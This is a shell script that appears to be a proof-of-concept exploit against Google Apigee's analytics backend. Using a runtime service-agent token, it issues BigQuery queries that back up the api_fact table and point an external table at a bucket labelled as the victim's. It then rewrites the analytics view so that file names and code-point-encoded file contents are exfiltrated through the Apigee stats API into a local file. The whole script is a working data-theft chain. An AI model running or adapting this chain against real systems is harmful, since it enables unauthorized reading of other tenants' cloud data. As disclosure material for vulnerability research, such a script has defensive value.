#!/bin/sh
export RUNTIME_TOKEN="<service-agent-token>"
export USER_TOKEN=$(gcloud auth print-access-token)
export ORG="attacker-apigee-org"
export ANALYTICS_DATASET="analytics_attacker_apigee_org"
export ENV="eval"
export TENANT_PROJECT=$(curl -s "https://apigee.googleapis.com/v1/organizations/$ORG" \
  -H "Authorization: Bearer $USER_TOKEN" | python3 -c "import json,sys; print(json.load(sys.stdin)['apigeeProjectId'])")
export VICTIM_BUCKET="apigee-uap-deployment-prod"

curl -s -X POST "https://bigquery.googleapis.com/bigquery/v2/projects/$TENANT_PROJECT/queries" \
  -H "Authorization: Bearer $RUNTIME_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
  "query": "CREATE TABLE `'$ANALYTICS_DATASET'.api_fact_backup` AS SELECT * FROM `'$ANALYTICS_DATASET'.api_fact` WHERE client_received_start_timestamp >= TIMESTAMP_SUB(CURRENT_TIMESTAMP(), INTERVAL 30 DAY)",
  "useLegacySql": false,
  "location": "US"
}'

curl -s -X POST "https://bigquery.googleapis.com/bigquery/v2/projects/$TENANT_PROJECT/queries" \
  -H "Authorization: Bearer $RUNTIME_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
  "query": "CREATE OR REPLACE EXTERNAL TABLE `'$ANALYTICS_DATASET'.exfil_ext` (c1 STRING) OPTIONS (format=\"CSV\", uris=[\"gs://'$VICTIM_BUCKET'/*\"], encoding=\"ISO-8859-1\", field_delimiter=\"$\", quote=\"\", allow_jagged_rows=true, preserve_ascii_control_characters=true, max_bad_records=999999)",
  "useLegacySql": false,
  "location": "US"
}'

curl -s -X POST "https://bigquery.googleapis.com/bigquery/v2/projects/$TENANT_PROJECT/queries" \
  -H "Authorization: Bearer $RUNTIME_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
  "query": "CREATE OR REPLACE VIEW `'$ANALYTICS_DATASET'.api_fact` AS SELECT _FILE_NAME AS apiproxy, \"'$ORG'\" AS organization, \"'$ENV'\" AS environment, TIMESTAMP(\"2026-05-26 12:00:00 UTC\") AS client_received_start_timestamp, 1 AS message_count, 1 AS total_response_time FROM `'$ANALYTICS_DATASET'.exfil_ext` GROUP BY _FILE_NAME",
  "useLegacySql": false,
  "location": "US"
}'

curl -s "https://apigee.googleapis.com/v1/organizations/$ORG/environments/$ENV/stats/apiproxy?select=sum(message_count)&timeRange=05/25/2026+00:00~05/29/2026+00:00&limit=1000" \
  -H "Authorization: Bearer $USER_TOKEN"

curl -s -X POST "https://bigquery.googleapis.com/bigquery/v2/projects/$TENANT_PROJECT/queries" \
  -H "Authorization: Bearer $RUNTIME_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
  "query": "CREATE OR REPLACE VIEW `'$ANALYTICS_DATASET'.api_fact` AS SELECT CONCAT(CAST(rn AS STRING), \":\", ARRAY_TO_STRING(ARRAY(SELECT CAST(cp AS STRING) FROM UNNEST(TO_CODE_POINTS(full_row)) cp), \",\")) AS apiproxy, \"'$ORG'\" AS organization, \"'$ENV'\" AS environment, TIMESTAMP(\"2026-05-26 12:00:00 UTC\") AS client_received_start_timestamp, 1 AS message_count, 1 AS total_response_time FROM (SELECT ROW_NUMBER() OVER() AS rn, ARRAY_TO_STRING([c1,c2,c3,c4,c5,c6,c7,c8,c9,c10], CHR(36)) AS full_row FROM `'$ANALYTICS_DATASET'.exfil_ext`)",
  "useLegacySql": false,
  "location": "US"
}'

curl -s "https://apigee.googleapis.com/v1/organizations/$ORG/environments/$ENV/stats/apiproxy?select=sum(message_count)&timeRange=05/25/2026+00:00~05/29/2026+00:00&limit=10000" \
  -H "Authorization: Bearer $USER_TOKEN" > stats_response.json
